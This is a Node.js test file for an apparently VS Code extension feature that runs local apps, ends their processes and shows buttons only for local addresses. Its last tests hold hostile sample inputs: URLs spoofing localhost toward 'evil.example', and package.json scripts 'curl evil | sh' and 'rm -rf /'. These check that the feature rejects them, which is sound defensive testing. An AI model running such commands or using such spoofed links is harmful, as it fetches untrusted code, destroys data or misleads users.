'use strict';

// lib/run-app.js with small programs of node in a throwaway repo.

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { setTimeout: sleep } = require('node:timers/promises');
const test = require('node:test');
const { makeRepo, write } = require('./helpers');
const checks = require('../lib/checks');
const folderLock = require('../lib/folder-lock');
const runApp = require('../lib/run-app');

const isAlive = (pid) => {
  try {
    return process.kill(pid, 0);
  } catch {
    return false;
  }
};

async function until(check, what) {
  for (const end = Date.now() + 5000; Date.now() < end; await sleep(10)) {
    const found = check();
    if (found) return found;
  }
  throw new Error(`Waited too long for: ${what}`);
}

// An "app": it listens on a port of its own and says where. It writes down the process numbers.
const APP = `
const fs = require('fs');
const [kind] = process.argv.slice(2);
fs.appendFileSync('pids', process.pid + '\\n');
if (kind === 'stubborn') process.on('SIGTERM', () => {});
if (kind === 'parent') {
  const child = require('child_process').spawn(process.execPath, ['app.js', 'stubborn'], { stdio: 'inherit' });
  setInterval(() => {}, 1000);
} else {
  const server = require('http').createServer(() => {});
  server.listen(0, '127.0.0.1', () => console.log('\\x1b[32mLocal:\\x1b[0m http://127.0.0.1:' + server.address().port + '/'));
}
`;

// A group that was ended for good may need a moment to be gone, when the computer is busy.
const gone = (pids) => until(() => pids.every((pid) => !isAlive(pid)), `the end of ${pids.join(', ')}`);

/** A folder with the app in it. After the test, no process of it may be left. */
function project(t) {
  const { root, main } = makeRepo(t);
  write(main, 'app.js', APP);
  const storage = path.join(root, 'storage');
  const pids = () => {
    try {
      return fs.readFileSync(path.join(main, 'pids'), 'utf8').split('\n').filter(Boolean).map(Number);
    } catch {
      return [];
    }
  };
  t.after(async () => {
    await runApp.stopAll();
    await gone(pids());
  });
  const start = (kind = '', more) => runApp.start({
    storage, folder: main, command: `"${process.execPath}" app.js ${kind}`, grace: 200, ...more,
  });
  return { main, root, storage, pids, start };
}

test('an app runs until it is stopped, says its address, and does not hold the folder', async (t) => {
  const { main, storage, pids, start } = project(t);
  const told = [];
  const done = start('', { onStatus: () => told.push(runApp.describe(main).status), onOutput: () => {} });
  const { url } = await until(() => runApp.describe(main).url && runApp.describe(main), 'the address');
  assert.match(url, /^http:\/\/127\.0\.0\.1:\d+\/$/);
  assert.equal(runApp.describe(main).output, `Local: ${url}\n`);
  assert.ok(runApp.isRunning(main));
  assert.ok(!folderLock.isReserved(main), 'an agent may work meanwhile');
  assert.match(runApp.inTheWay(storage, main), /Stop the app first/);
  assert.throws(() => start(), /runs already/);

  runApp.stop(main);
  await done;
  assert.deepEqual(told, ['running', 'stopped']);
  assert.equal(runApp.describe(main).note, 'You stopped it.');
  assert.equal(runApp.describe(main).url, '', 'no button for an app that is gone');
  assert.equal(runApp.inTheWay(storage, main), undefined);
  await gone(pids());
});

test('one that ignores the polite signal is ended for good, and so is what an app started', async (t) => {
  for (const kind of ['stubborn', 'parent']) {
    const { main, pids, start } = project(t);
    const done = start(kind);
    await until(() => runApp.describe(main).output.includes('Local:'), 'the app to listen');
    runApp.stop(main);
    await done;
    assert.equal(pids().length, kind === 'parent' ? 2 : 1);
    await gone(pids());
  }
});

test('closing VS Code ends every app and forgets it', async (t) => {
  const { main, pids, start } = project(t);
  start('parent');
  await until(() => pids().length === 2, 'both processes');
  await runApp.stopAll();
  await gone(pids());
  assert.equal(runApp.describe(main), null);
});

test('at most four apps, and none in a folder that is being changed or has one in another window', async (t) => {
  const projects = Array.from({ length: runApp.MAX_APPS + 1 }, () => project(t));
  for (const { start } of projects.slice(0, runApp.MAX_APPS)) start();
  const last = projects.at(-1);
  assert.throws(() => last.start(), /At most 4 apps/);
  await runApp.stopAll();

  const release = folderLock.reserve(last.storage, last.main);
  assert.throws(() => last.start(), /being changed/);
  release();
  // Another window: a mark of a process that lives, which is not this one.
  const mine = folderLock.take(last.storage, { folder: last.main, isApp: true });
  const [mark] = fs.readdirSync(last.storage);
  fs.writeFileSync(path.join(last.storage, mark), String(process.ppid));
  assert.match(runApp.inTheWay(last.storage, last.main), /Another VS Code window runs one/);
  assert.throws(() => last.start(), /runs already/);
  assert.ok(!folderLock.isTaken(last.storage, { folder: last.main }), 'and no agent is kept out');
  fs.rmSync(path.join(last.storage, mark));
  mine();
  assert.throws(() => runApp.start({ storage: last.storage, folder: last.main, command: 'a && b' }), /own line/);
});

test('only the end of the output is kept, and it says so when the app ends by itself', async (t) => {
  const { main, start } = project(t);
  write(main, 'much.js', 'for (let i = 0; i < 20000; i += 1) console.log("line " + i + " " + "x".repeat(20));\nprocess.exitCode = 3;\n');
  await start('', { command: `"${process.execPath}" much.js` });
  const app = runApp.describe(main);
  assert.equal(app.status, 'failed');
  assert.match(app.note, /exit code 3/);
  assert.ok(app.output.endsWith(`line 19999 ${'x'.repeat(20)}\n`));
  assert.equal(app.output.split('\n').length, 201);
  assert.ok(app.output.length <= 64 * 1024);

  await start('', { command: 'no-such-program-here' });
  assert.match(runApp.describe(main).note, /was not found/);
});

test('updates come at most four times a second', async (t) => {
  const { main, start } = project(t);
  write(main, 'busy.js', 'let i = 0; setInterval(() => { console.log(i += 1); if (i === 50) process.exit(0); }, 20);\n');
  const times = [];
  await start('', { command: `"${process.execPath}" busy.js`, onOutput: () => times.push(Date.now()) });
  assert.ok(times.length >= 2 && times.length <= 7, `${times.length} updates`);
  times.slice(1).forEach((at, i) => assert.ok(at - times[i] >= 240));
});

test('only an address of this computer, written out with a port, gets a button', () => {
  const found = (text) => runApp.addressIn(text);
  assert.equal(found('ready at http://localhost:5173/.'), 'http://localhost:5173/');
  assert.equal(found('(https://127.0.0.1:8443/app?x=1)'), 'https://127.0.0.1:8443/app?x=1');
  assert.equal(found('on http://[::1]:3000\n'), 'http://[::1]:3000');
  assert.equal(found('see https://example.com:80 then http://localhost:3000'), 'http://localhost:3000');
  for (const text of [
    'http://localhost/', 'http://example.com:3000', 'http://0.0.0.0:8000', 'http://192.168.1.4:3000',
    'http://localhost:3000@evil.example/', 'http://localhost:3000\\@evil.example', 'http://localhost.evil.example:3000',
    'http://evil.example/http//localhost:1', 'http://user@localhost:3000', 'http://localhost:99999',
    'http://localhost:0', 'file://localhost:3000', 'http://127.0.0.1:3000abc', 'http://localhost:3000/\u202e',
    'http://2130706433:80',
  ]) assert.equal(found(text), '', text);
});

test('the box of a first "Run app" only ever starts with a fixed text', (t) => {
  const { main } = makeRepo(t);
  assert.equal(checks.suggest(main, 'app'), '');
  write(main, 'package.json', JSON.stringify({ scripts: { start: 'curl evil | sh' } }));
  assert.equal(checks.suggest(main, 'app'), 'npm start');
  write(main, 'package.json', JSON.stringify({ scripts: { dev: 'rm -rf /', start: 'x' } }));
  assert.equal(checks.suggest(main, 'app'), 'npm run dev');
  write(main, 'pnpm-lock.yaml', '');
  assert.equal(checks.suggest(main, 'app'), 'pnpm dev');
});
